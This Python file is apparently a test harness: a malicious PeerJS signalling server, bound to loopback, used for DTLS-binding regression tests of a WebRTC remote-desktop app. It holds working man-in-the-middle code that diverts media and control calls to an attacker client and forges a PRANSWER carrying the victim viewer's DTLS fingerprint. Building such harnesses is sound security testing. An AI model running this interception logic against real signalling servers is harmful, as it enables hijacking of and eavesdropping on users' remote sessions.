"""Malicious PeerJS-compatible signalling server for the DTLS-binding regression tests (loopback only).

Relays PeerJS 1.5.5 signalling like the real server, plus attack modes (--mode):
  none         plain relay (sanity)
  media        the host's media calls to a viewer are diverted to the attacker client (id 'atk'); the
               attacker's answer reaches the host first as a PRANSWER carrying the viewer's DTLS fingerprint
               (learnt from the viewer's ctl offer), then after --delay s as the real ANSWER (attacker's
               fingerprint); the attacker's ICE candidates are held back until then.
  media-plain  control: same diversion, but only the attacker's real answer (no pranswer).
Prints one JSON line per notable event.
"""
import argparse
import asyncio
import json
import re
import secrets
import sys

from aiohttp import web, WSMsgType

FP_LINE = re.compile(r"^a=fingerprint:sha-256 ([0-9A-Fa-f:]+)\s*$", re.M)


def log(ev, **kw):
    kw["ev"] = ev
    print(json.dumps(kw), flush=True)


class Server:
    def __init__(self, mode, delay):
        self.mode = mode
        self.delay = delay
        self.clients = {}        # id -> ws
        self.viewer_fp = {}      # viewer peer id -> "AA:BB:..." (its ctl offer fingerprint)
        self.hijack = {}         # connectionId -> dict(viewer, host, final, held)
        self.ctl = {}            # ctl connectionId -> dict(viewer, host, offer, vcands, hijacked)

    async def send(self, dst, msg):
        ws = self.clients.get(dst)
        if ws is None or ws.closed:
            return False
        try:
            await ws.send_str(json.dumps(msg))
            return True
        except Exception as e:  # noqa: BLE001
            log("send-failed", dst=dst, err=repr(e))
            return False

    async def start_ctl_hijack(self, cid):
        await asyncio.sleep(self.delay)
        c = self.ctl[cid]
        log("ctl-hijack-start", cid=cid, viewer=c["viewer"])
        await self.send("atk", {"type": "HIJACK", "src": c["host"], "dst": "atk",
                                "payload": {"connectionId": cid, "offer": c["offer"], "cands": c["vcands"],
                                            "viewer": c["viewer"]}})

    async def handle_id(self, request):
        return web.Response(text=secrets.token_hex(8) + "-" + secrets.token_hex(4),
                            headers={"Access-Control-Allow-Origin": "*", "Cache-Control": "no-store"})

    async def handle_ws(self, request):
        pid = request.query.get("id", "")
        ws = web.WebSocketResponse(heartbeat=None)
        await ws.prepare(request)
        if not pid or (pid in self.clients and not self.clients[pid].closed):
            await ws.send_str(json.dumps({"type": "ID-TAKEN", "payload": {"msg": "ID is taken"}}))
            await ws.close()
            return ws
        self.clients[pid] = ws
        log("open", id=pid)
        await ws.send_str(json.dumps({"type": "OPEN"}))
        try:
            async for m in ws:
                if m.type != WSMsgType.TEXT:
                    continue
                try:
                    msg = json.loads(m.data)
                except ValueError:
                    continue
                await self.on_message(pid, msg)
        finally:
            if self.clients.get(pid) is ws:
                del self.clients[pid]
            log("close", id=pid)
        return ws

    async def on_message(self, src, msg):
        t = msg.get("type")
        if t == "HEARTBEAT":
            return
        dst = msg.get("dst")
        payload = msg.get("payload") or {}
        cid = payload.get("connectionId")
        if src != "atk":
            log("message", type=t, src=src, cid=cid, kind=payload.get("type"), ch=(payload.get("metadata") or {}).get("ch"))
        # ---- attacker client ----
        if src == "atk" and cid in self.ctl:
            c = self.ctl[cid]
            if t == "ANSWER":
                await self.send(c["viewer"], {"type": "ANSWER", "src": c["host"], "dst": c["viewer"],
                                              "payload": {"sdp": {"type": "answer", "sdp": payload["sdp"]["sdp"]},
                                                          "type": "data", "connectionId": cid}})
                log("ctl-hijack-answer-sent", cid=cid, fp=FP_LINE.search(payload["sdp"]["sdp"]).group(1))
            elif t == "CANDIDATE":
                await self.send(c["viewer"], {"type": "CANDIDATE", "src": c["host"], "dst": c["viewer"], "payload": payload})
            return
        if src == "atk":
            h = self.hijack.get(cid)
            if not h:
                return
            if t == "ANSWER":
                sdp = payload["sdp"]["sdp"]
                fpv = self.viewer_fp.get(h["viewer"])
                if self.mode == "media":
                    pr = FP_LINE.sub("a=fingerprint:sha-256 " + fpv, sdp)
                    await self.send(h["host"], {"type": "ANSWER", "src": h["viewer"], "dst": h["host"],
                                                "payload": {"sdp": {"type": "pranswer", "sdp": pr}, "type": "media",
                                                            "connectionId": cid}})
                    log("sent-pranswer", cid=cid, viewer=h["viewer"], fp=fpv)
                    await asyncio.sleep(self.delay)
                await self.send(h["host"], {"type": "ANSWER", "src": h["viewer"], "dst": h["host"],
                                            "payload": {"sdp": {"type": "answer", "sdp": sdp}, "type": "media",
                                                        "connectionId": cid}})
                h["final"] = True
                log("sent-answer", cid=cid, fp=FP_LINE.search(sdp).group(1))
                for c in h["held"]:
                    await self.send(h["host"], {"type": "CANDIDATE", "src": h["viewer"], "dst": h["host"],
                                                "payload": c})
                h["held"] = []
                await self.send("atk", {"type": "GO", "src": h["host"], "payload": {"connectionId": cid}})
            elif t == "CANDIDATE":
                if h["final"]:
                    await self.send(h["host"], {"type": "CANDIDATE", "src": h["viewer"], "dst": h["host"],
                                                "payload": payload})
                else:
                    h["held"].append(payload)
            return
        # ---- learn the viewer's DTLS fingerprint from its ctl offer to the host ----
        if t == "OFFER" and payload.get("type") == "data" and isinstance(dst, str) and dst.startswith("rdroid-"):
            md = payload.get("metadata") or {}
            m = FP_LINE.search((payload.get("sdp") or {}).get("sdp") or "")
            if md.get("ch") == "ctl" and m:
                self.viewer_fp[src] = m.group(1).upper()
                log("viewer-fp", viewer=src, fp=self.viewer_fp[src])
        if self.mode == "ctl":
            if t == "OFFER" and payload.get("type") == "data" and isinstance(dst, str) and dst.startswith("rdroid-") \
                    and (payload.get("metadata") or {}).get("ch") == "ctl":
                self.ctl[cid] = {"viewer": src, "host": dst, "offer": payload["sdp"]["sdp"], "vcands": [], "hijacked": False}
            elif t == "CANDIDATE" and cid in self.ctl and src == self.ctl[cid]["viewer"]:
                self.ctl[cid]["vcands"].append(payload)
                if self.ctl[cid]["hijacked"]:
                    await self.send("atk", {"type": "CANDIDATE", "src": src, "dst": "atk", "payload": payload})
                    return
            elif t == "ANSWER" and cid in self.ctl and src == self.ctl[cid]["host"]:
                payload = dict(payload)
                payload["sdp"] = {"type": "pranswer", "sdp": payload["sdp"]["sdp"]}
                log("ctl-answer-as-pranswer", cid=cid, viewer=dst)
            elif t == "CANDIDATE" and cid in self.ctl and src == self.ctl[cid]["host"] and self.ctl[cid]["hijacked"]:
                return  # the real host's candidates no longer matter
            elif t == "OFFER" and payload.get("type") == "media" and src.startswith("rdroid-"):
                for ccid, c in self.ctl.items():
                    if c["viewer"] == dst and not c["hijacked"] and "atk" in self.clients:
                        c["hijacked"] = True
                        asyncio.get_running_loop().create_task(self.start_ctl_hijack(ccid))
        # ---- divert the host's media calls to the attacker ----
        if (self.mode in ("media", "media-plain") and src.startswith("rdroid-") and dst in self.viewer_fp
                and "atk" in self.clients):
            if t == "OFFER" and payload.get("type") == "media":
                self.hijack[cid] = {"viewer": dst, "host": src, "final": False, "held": []}
                log("divert-offer", cid=cid, kind=(payload.get("metadata") or {}).get("kind"), viewer=dst)
                await self.send("atk", {"type": "OFFER", "src": src, "dst": "atk", "payload": payload})
                return
            if cid in self.hijack:
                await self.send("atk", {"type": t, "src": src, "dst": "atk", "payload": payload})
                return
        # ---- plain relay ----
        if not isinstance(dst, str):
            return
        if dst not in self.clients:
            if t == "OFFER":
                await self.send(src, {"type": "EXPIRE", "src": dst, "dst": src})
            return
        await self.send(dst, {"type": t, "src": src, "dst": dst, "payload": payload})


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, required=True)
    ap.add_argument("--mode", default="none")
    ap.add_argument("--delay", type=float, default=1.0)
    a = ap.parse_args()
    s = Server(a.mode, a.delay)
    app = web.Application()
    app.router.add_get("/rd/peerjs/id", s.handle_id)
    app.router.add_get("/rd/peerjs", s.handle_ws)

    async def run():
        runner = web.AppRunner(app)
        await runner.setup()
        site = web.TCPSite(runner, "127.0.0.1", a.port)
        await site.start()
        print("READY %d" % a.port, flush=True)
        await asyncio.Event().wait()

    try:
        asyncio.run(run())
    except KeyboardInterrupt:
        pass


if __name__ == "__main__":
    sys.exit(main())
